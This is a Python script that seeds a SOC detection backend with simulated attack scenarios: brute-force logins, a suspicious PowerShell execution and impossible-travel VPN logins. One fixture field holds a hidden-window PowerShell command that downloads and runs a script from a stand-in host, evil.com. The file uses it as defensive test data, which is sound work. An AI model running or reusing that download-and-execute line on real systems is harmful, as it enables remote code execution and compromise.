import sys
import os
import uuid
from datetime import datetime, timedelta

# Add project root to sys.path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), '../..')))

from backend.core.database import engine, Base, SessionLocal
from backend.models import events, cases, iocs
from backend.pipeline.parser import parse_and_normalize_event
from backend.services.detection import run_detection_engine

def reset_db():
    print("Dropping all tables...")
    Base.metadata.drop_all(bind=engine)
    print("Creating all tables...")
    Base.metadata.create_all(bind=engine)

def seed_data():
    db = SessionLocal()
    
    # 1. Scenario A: Brute Force + Suspicious PowerShell
    print("Seeding Scenario A (Account Compromise)...")
    base_time = datetime.utcnow() - timedelta(minutes=60)
    
    # 5 failed logins
    for i in range(5):
        raw = {
            "EventID": 4625,
            "TargetUserName": "admin",
            "Computer": "WIN-SOC-01",
            "IpAddress": "10.0.0.50",
            "EventTime": (base_time + timedelta(seconds=i*2)).isoformat()
        }
        norm = parse_and_normalize_event(raw, "sysmon", db)
        run_detection_engine(norm, db)
        
    # 1 success
    raw_success = {
        "EventID": 4624,
        "TargetUserName": "admin",
        "Computer": "WIN-SOC-01",
        "IpAddress": "10.0.0.50",
        "EventTime": (base_time + timedelta(seconds=12)).isoformat()
    }
    norm = parse_and_normalize_event(raw_success, "sysmon", db)
    alert = run_detection_engine(norm, db)
    
    # PowerShell
    raw_ps = {
        "EventID": 1,
        "User": "admin",
        "Computer": "WIN-SOC-01",
        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "CommandLine": "powershell.exe -nop -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')\"",
        "UtcTime": (base_time + timedelta(seconds=15)).isoformat()
    }
    norm = parse_and_normalize_event(raw_ps, "sysmon", db)
    run_detection_engine(norm, db)

    # Auto-escalate the Brute force alert if generated
    if alert:
        print(f"Escalating alert {alert.id} to Case...")
        case_id = "CASE-2026-0001"
        new_case = cases.Case(
            id=case_id,
            title=f"Escalated: {alert.rule_name or alert.rule_id}",
            priority=alert.severity,
            status="OPEN"
        )
        db.add(new_case)
        alert.status = "ESCALATED"
        alert.case_id = case_id
        db.commit()
    
    # 2. Scenario B: Impossible Travel VPN
    print("Seeding Scenario B (VPN Anomaly)...")
    base_time = datetime.utcnow() - timedelta(minutes=30)
    
    # Normal US login
    raw_vpn1 = {
        "type": "vpn_session",
        "action": "login",
        "username": "Michel John",
        "src_ip": "167.132.179.121", # US
        "timestamp": base_time.isoformat()
    }
    norm = parse_and_normalize_event(raw_vpn1, "vpn", db)
    run_detection_engine(norm, db)
    
    # Israel login
    raw_vpn2 = {
        "type": "vpn_session",
        "action": "login",
        "username": "Michel John",
        "src_ip": "46.116.54.53", # Israel
        "timestamp": (base_time + timedelta(minutes=15)).isoformat()
    }
    norm = parse_and_normalize_event(raw_vpn2, "vpn", db)
    run_detection_engine(norm, db)
    
    db.commit()
    db.close()
    print("Database seeded successfully.")

if __name__ == "__main__":
    reset_db()
    seed_data()
